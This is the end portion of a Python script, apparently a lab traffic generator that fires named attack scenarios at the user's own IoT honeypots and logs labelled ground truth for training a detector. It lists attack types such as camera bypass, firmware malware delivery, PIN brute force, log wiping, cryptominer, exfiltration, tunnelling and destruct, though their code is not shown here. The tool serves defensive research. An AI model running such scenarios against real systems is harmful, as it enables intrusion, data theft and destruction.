    "cam_bypass": "protocol_exploit", "cam_inject": "protocol_exploit", "firmware": "malware_delivery",
    "snapshots": "brute_force", "pin_brute": "brute_force", "unlock_replay": "botnet_c2",
    "log_wipe": "protocol_exploit", "sensor_spoof": "botnet_c2", "alarm_off": "botnet_c2",
    "sensor_flood": "botnet_c2",
    "cryptominer": "malware_delivery", "destruct": "malware_delivery",
    "exfil": "botnet_c2", "tunnel": "botnet_c2",
}
DEVICE_ATTACKS = ["cam_bypass", "cam_inject", "firmware", "snapshots", "pin_brute", "unlock_replay",
                  "log_wipe", "sensor_spoof", "alarm_off", "sensor_flood"]


def local_ips(cfg):
    """Addresses under which the honeypots see this machine."""
    ips = set()
    for host in {cfg.host, cfg.http_host, cfg.telnet_host, cfg.mqtt_host, cfg.rtsp_host}:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((host, 9))             # UDP connect sends nothing
            ips.add(s.getsockname()[0])
            s.close()
        except OSError:
            pass
    return sorted(ips)


def record_truth(cfg, name, start, end):
    if not cfg.ground_truth or name not in SCENARIO_CLASS:
        return                               # rule-only scenarios (e.g. dos) are not an ML class
    row = {"scenario": name, "class": SCENARIO_CLASS[name], "seed": cfg.seed,
           "ips": sorted(set(local_ips(cfg)) | set(cfg.seen_as or [])),
           "start": datetime.fromtimestamp(start, timezone.utc).isoformat(),
           "end": datetime.fromtimestamp(end, timezone.utc).isoformat()}
    with open(cfg.ground_truth, "a", encoding="utf-8") as f:
        f.write(json.dumps(row) + "\n")


SCENARIOS = {
    "scan": scn_scan, "brute": scn_brute, "stuffing": scn_stuffing, "payload": scn_payload,
    "discovery": scn_discovery, "c2": scn_c2, "webscan": scn_webscan, "ics": scn_ics,
    "camera": scn_camera, "stream": scn_stream, "benign": scn_benign,
    "cam_bypass": scn_cam_bypass, "cam_inject": scn_cam_inject, "firmware": scn_firmware,
    "snapshots": scn_snapshots, "pin_brute": scn_pin_brute, "unlock_replay": scn_unlock_replay,
    "log_wipe": scn_log_wipe, "sensor_spoof": scn_sensor_spoof, "alarm_off": scn_alarm_off,
    "sensor_flood": scn_sensor_flood, "dos": scn_dos,
    "cryptominer": scn_cryptominer, "exfil": scn_exfil, "tunnel": scn_tunnel, "destruct": scn_destruct,
}


def main():
    ap = argparse.ArgumentParser(description="HoneyBot-IoT traffic generator (lab use only)")
    ap.add_argument("--host", default="127.0.0.1", help="SSH/scan target host")
    ap.add_argument("--http-host", dest="http_host")
    ap.add_argument("--telnet-host", dest="telnet_host")
    ap.add_argument("--mqtt-host", dest="mqtt_host")
    ap.add_argument("--rtsp-host", dest="rtsp_host")
    ap.add_argument("--ssh-port", type=int, default=2222)
    ap.add_argument("--telnet-port", type=int, default=2323)
    ap.add_argument("--http-port", type=int, default=8080)
    ap.add_argument("--lock-port", type=int, default=8081)
    ap.add_argument("--sensor-port", type=int, default=8082)
    ap.add_argument("--mqtt-port", type=int, default=1883)
    ap.add_argument("--rtsp-port", type=int, default=8554)
    ap.add_argument("--wordlist", default=os.path.join(HERE, "wordlist.txt"))
    ap.add_argument("-s", "--scenario", action="append", choices=list(SCENARIOS) + ["all", "devices"],
                    help="scenario(s) to run (default: all; 'devices' = the 10 device-specific attacks)")
    ap.add_argument("--rounds", type=int, default=1, help="repeat the whole set N times")
    ap.add_argument("--seed", type=int, default=None)
    ap.add_argument("--ground-truth", default=os.environ.get("GROUND_TRUTH"),
                    help="append one JSON line per scenario run (class, source IPs, start, end)")
    ap.add_argument("--seen-as", action="append",
                    help="extra source IP under which the honeypot sees this machine (NAT)")
    ap.add_argument("--vary", action="store_true",
                    help="randomised scenario variants (training data for Module 8)")
    ap.add_argument("--gap", type=float, default=0.4,
                    help="seconds between scenarios; HTTP sessions stay open for 300 s, so use 310 for clean labels")
    ap.add_argument("--confirm-own-honeypot", action="store_true",
                    help="acknowledge the target is a honeypot you operate")
    cfg = ap.parse_args()

    for attr, default in (("http_host", "host"), ("telnet_host", "host"),
                          ("mqtt_host", "host"), ("rtsp_host", "host")):
        if getattr(cfg, attr) is None:
            setattr(cfg, attr, getattr(cfg, default))
    if cfg.seed is not None:
        random.seed(cfg.seed)
    cfg.creds = load_wordlist(cfg.wordlist)

    private = cfg.host.startswith(("127.", "10.", "192.168.", "172.")) or \
        cfg.host in ("localhost", "ssh_honeypot") or not any(c.isdigit() for c in cfg.host.split(".")[0])
    if not (private or cfg.confirm_own_honeypot):
        print("Refusing to run against a non-local host without --confirm-own-honeypot.\n"
              "Only ever point this at a honeypot you operate.", file=sys.stderr)
        sys.exit(2)
    if paramiko is None:
        print("WARNING: paramiko not installed — SSH scenarios will be skipped.", file=sys.stderr)

    chosen = cfg.scenario or ["all"]
    names = list(SCENARIOS) if "all" in chosen else \
        [n for c in chosen for n in (DEVICE_ATTACKS if c == "devices" else [c])]
    print(f"HoneyBot-IoT simulator → {cfg.host}  scenarios={names}  rounds={cfg.rounds}")
    for rnd in range(cfg.rounds):
        if cfg.rounds > 1:
            print(f"── round {rnd + 1}/{cfg.rounds} ──")
        for name in names:
            start = time.time()
            try:
                (VARIED.get(name, SCENARIOS[name]) if cfg.vary else SCENARIOS[name])(cfg)
            except Exception as e:
                log(name, f"error: {e}")
            record_truth(cfg, name, start, time.time())
            time.sleep(cfg.gap * random.uniform(0.8, 1.2))
    print("done. Check the dashboard, then: POST /api/detect to classify immediately.")


if __name__ == "__main__":
    main()
